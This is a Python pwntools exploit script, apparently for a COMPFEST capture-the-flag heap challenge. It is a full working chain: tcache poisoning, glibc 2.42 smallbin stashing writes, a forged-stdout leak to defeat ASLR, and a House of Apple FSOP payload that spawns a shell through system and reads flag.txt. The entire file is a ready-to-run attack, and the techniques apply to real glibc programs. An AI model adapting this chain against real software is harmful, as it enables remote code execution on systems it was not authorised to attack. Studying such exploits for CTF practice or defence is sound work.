#!/usr/bin/env python3
"""Remote exploit for the intended 未来日記 allocator/FSOP chain.

The exact heap and libc bases used for FSOP come from the forged-stdout arena
leak.  This version never reads process maps or process memory.  The challenge
reveals half of the first safe-linking byte, so the remaining nibble is handled
with bounded connection retries.  The endpoint is the team instance supplied
with the challenge; this script does not probe any other host or port.
"""
from pwn import *
import os
import time


context.binary = ELF('./chall-local', checksec=False)
libc = ELF('./libc.so.6', checksec=False)
context.log_level = os.environ.get('LOG', 'info')
HOST = os.environ.get('HOST', 'REMOTE_HOST')
PORT = int(os.environ.get('PORT', '5001'))
FAST = False


def menu(io, choice):
    io.sendlineafter(b'>> ', str(choice).encode())


def add(io, idx, size):
    if FAST:
        io.send(b'1\n' + str(idx).encode() + b'\n' + str(size).encode() + b'\n')
        return
    menu(io, 1)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendlineafter(b'size: ', str(size).encode())


def delete(io, idx):
    if FAST:
        io.send(b'2\n' + str(idx).encode() + b'\n')
        return
    menu(io, 2)
    io.sendlineafter(b'idx: ', str(idx).encode())


def edit(io, idx, data):
    if FAST:
        # stdin is unbuffered.  Supplying scanf's two lines and exactly the
        # short read() payload together removes one RTT without allowing the
        # raw read to consume any part of the next command.
        io.send(b'3\n' + str(idx).encode() + b'\n' + data)
        io.recvuntil(b'content: ')
        io.recvuntil(b'>> ')
        return
    menu(io, 3)
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendafter(b'content: ', data)


def predict(io):
    menu(io, 4)
    io.recvuntil(b'TAKE THIS: ')
    return int(io.recvline(), 16)


# Once stdout is damaged there are no dependable prompts.  Small delays keep
# scanf's stdio buffering from stealing bytes meant for the raw read() in edit.
def blind_add(io, idx, size):
    io.send(b'1\n' + str(idx).encode() + b'\n' + str(size).encode() + b'\n')
    time.sleep(0.04)


def blind_delete(io, idx):
    io.send(b'2\n' + str(idx).encode() + b'\n')
    time.sleep(0.04)


def blind_edit(io, idx, data):
    io.send(b'3\n' + str(idx).encode() + b'\n' + data)
    # There are no usable acknowledgements after stdout corruption.  Leave a
    # conservative application-processing gap so read() cannot absorb bytes
    # from the following command under a CPU-throttled jail.
    time.sleep(0.30)


def bootstrap(io, boot_hi):
    """Return overlapping aliases F and E=F-0x10 using a one-byte poison."""
    add(io, 0, 0x408)
    disclosed = predict(io)

    global FAST
    FAST = True

    delete(io, 0)
    edit(io, 0, b'\0' * 16)           # clear e->key
    delete(io, 0)                     # tcache list F -> F
    edit(io, 0, p8((boot_hi << 4) | disclosed))
    add(io, 1, 0x408)                 # F
    add(io, 6, 0x408)                 # E = F - 0x10
    return disclosed


def early_boot_oracle(io, disclosed):
    """Reject a wrong safe-link high nibble before the expensive stashes.

    If idx6 really is E, forging F as a 0x30 chunk makes the final allocation
    land at heap+0xfd0, on the original prediction page.  Every other decoded
    candidate leaves F at size 0x410 and advances that allocation to the next
    page, changing the prediction nibble by one.  This is an exact behavioral
    oracle and does not inspect process memory.
    """
    edit(io, 6, p64(0) + p64(0x31))
    delete(io, 1)
    edit(io, 1, b'\0' * 16)
    delete(io, 1)
    add(io, 0, 0x20)
    add(io, 2, 0x500)
    add(io, 3, 0x390)
    add(io, 0, 8)
    return predict(io) == disclosed


def prepare_stash(io, req, target_off, libc_page_nibble, first=False):
    """Prepare a glibc-2.42 smallbin tcache-stashing write.

    Triggering malloc(req) later writes that smallbin's libc sentinel to
    libc_base+target_off.  Only the low two bytes of C->bk are changed.
    """
    nb = req + 0x10

    # Manufacture an empty tcache root with exactly two available slots.
    edit(io, 6, p64(0) + p64(nb | 1))
    for i in range(6):
        if i:
            edit(io, 1, b'\0' * 16)
        delete(io, 1)
    edit(io, 6, p64(0) + p64((nb + 0x10) | 1))
    edit(io, 1, b'\0' * 16)
    delete(io, 1)                     # adjacent bin writes encoded NULL
    edit(io, 6, p64(0) + p64(nb | 1))
    add(io, 0, req)                   # consume F, leaving root NULL/2 slots

    # Two fillers followed by guarded A/B/C chunks of this size.
    guard = 0x18 if first else req + 0x20
    add(io, 1, req)
    add(io, 2, req)                   # A
    add(io, 3, guard)
    add(io, 3, req)                   # B
    add(io, 4, guard)
    add(io, 4, req)                   # C
    add(io, 5, guard)

    delete(io, 0)
    delete(io, 1)                     # fill tcache
    delete(io, 2)
    delete(io, 3)
    delete(io, 4)                     # A/B/C -> smallbin on glibc 2.42
    add(io, 5, 0x500)                 # force allocator maintenance
    add(io, 0, req)
    add(io, 1, req)                   # drain tcache, leaving two slots

    # Stash order repairs the eight fd bytes.  The final unlink performs
    # *(target) = smallbin_sentinel.
    bk_low = ((libc_page_nibble << 12) + target_off - 0x10) & 0xffff
    edit(io, 4, b'X' * 8 + p16(bk_low))


def parse_arena_leak(data):
    stdout_off = libc.sym['_IO_2_1_stdout_']
    for off in range(max(0, len(data) - 0x20)):
        heap_ptr = u64(data[off + 0x10:off + 0x18])
        libc_ptr = u64(data[off + 0x18:off + 0x20])
        # The early bootstrap oracle advances the top chunk by 0x8d0 before
        # the first stash.  Its first C header is therefore heap+0x1200.
        heap = heap_ptr - 0x1200
        libc_base = libc_ptr - (stdout_off + 0x10)
        if (heap & 0xfff) == 0 and (libc_base & 0xfff) == 0:
            if 0x500000000000 <= heap < 0x600000000000 and \
                    0x100000000000 <= libc_base < 0x800000000000:
                return off, heap, libc_base
    return None


def finish(io, heap, libc_base):
    """Exact-sized tcache poison to stdout, then House of Apple.

    Every raw read before stdout is replaced receives its complete stale size.
    The final request is 0xe0, exactly the FILE payload length, so the shell
    command can safely follow it in the same TCP write without a timing race.
    """
    f = heap + 0x310
    stdout = libc_base + libc.sym['_IO_2_1_stdout_']

    # Reclassify F into the untouched 0xf0 tcache bin.  Full-length payloads
    # prevent read() from ever consuming bytes belonging to the next command.
    blind_edit(io, 6, (p64(0) + p64(0xf1)).ljust(0x408, b'\0'))
    blind_delete(io, 1)
    blind_edit(io, 1, b'\0' * 0xb0)
    blind_delete(io, 1)
    blind_edit(io, 1, p64(stdout ^ (f >> 12)).ljust(0xb0, b'\0'))
    blind_add(io, 3, 0xe0)            # F; tcache root becomes stdout

    # idx3 is only 0xe0 bytes long.  The stale E alias in idx6 spans F, so use
    # it to install fake wide_data and the unchecked wide vtable after F pops.
    wide = flat({
        0x18: p64(0),
        0x30: p64(0),
        0xe0: p64(f + 0x100),
        0x168: p64(libc_base + libc.sym.system),
    }, filler=b'\0', length=0x180)
    e_payload = (p64(0) + p64(0xf1) + wide).ljust(0x408, b'\0')
    blind_edit(io, 6, e_payload)
    blind_add(io, 4, 0xe0)            # stdout, with sizes[4] exactly 0xe0

    fake_stdout = flat({
        0x00: b'  sh;\0\0\0',
        0x20: p64(0),
        0x28: p64(1),
        0x88: p64(libc_base + 0x236790),
        0xa0: p64(f),
        0xc0: p32(0),
        0xd8: p64(libc_base + libc.sym['_IO_wfile_jumps'] - 0x20),
    }, filler=b'\0', length=0xe0)
    io.send(b'3\n4\n' + fake_stdout +
            b'echo __MIRAI_PWNED__; cat flag.txt\n')
    return io.recvuntil(b'}', timeout=5)


def one_attempt(boot_hi):
    global FAST
    FAST = False
    io = remote(HOST, PORT, timeout=4)
    try:
        disclosed = bootstrap(io, boot_hi)
        if not early_boot_oracle(io, disclosed):
            if args.DIAG:
                print(f'[-] guess {boot_hi:x}: rejected by boot oracle',
                      flush=True)
            return None
        # The observed service mapping is at least 64 KiB aligned, so this
        # nibble is zero.  LIBC can override it if deployment changes.
        libc_nibble = int(args.LIBC or '0', 0) & 0xf
        stdout_off = libc.sym['_IO_2_1_stdout_']

        # First write prepares the arena start as stdout->_IO_write_base.
        prepare_stash(io, 0x90, stdout_off + 0x20, libc_nibble, first=True)

        # An unaligned pointer write derives FILE flags from canonical libc
        # address bytes.  Useful runs clear NO_WRITES and set both APPENDING
        # and CURRENTLY_PUTTING; ASLR makes this probabilistic.
        flag_k = int(args.K or '4', 0)
        prepare_stash(io, 0xb0, stdout_off - flag_k, libc_nibble)
        add(io, 0, 0xb0)              # corrupt flags
        time.sleep(0.04)
        blind_add(io, 2, 0x90)        # lower write_base and flush libc arena
        leak = io.recvrepeat(0.6)
        parsed = parse_arena_leak(leak)
        if not parsed:
            return None
        off, heap, libc_base = parsed
        print(f'[+] arena leak @{off:#x}: heap={heap:#x}, libc={libc_base:#x}',
              flush=True)
        proof = finish(io, heap, libc_base)
        if b'__MIRAI_PWNED__' not in proof or b'COMPFEST18{' not in proof:
            return None
        return proof
    except (EOFError, PwnlibException, ValueError, AssertionError) as exc:
        if args.DIAG:
            print(f'[-] guess {boot_hi:x}: {type(exc).__name__}: {exc}', flush=True)
        return None
    finally:
        io.close()


def main():
    count = int(args.COUNT or '128', 0)
    first_guess = int(args.BOOT or '0', 0) & 0xf
    for attempt in range(1, count + 1):
        guess = first_guess if args.FIXED else (first_guess + attempt - 1) & 0xf
        print(f'[*] remote attempt {attempt}/{count} '
              f'(bootstrap high nibble {guess:x})', flush=True)
        proof = one_attempt(guess)
        if proof:
            print(proof.decode(errors='replace'))
            return
    raise SystemExit('remote retry limit exhausted')


if __name__ == '__main__':
    main()
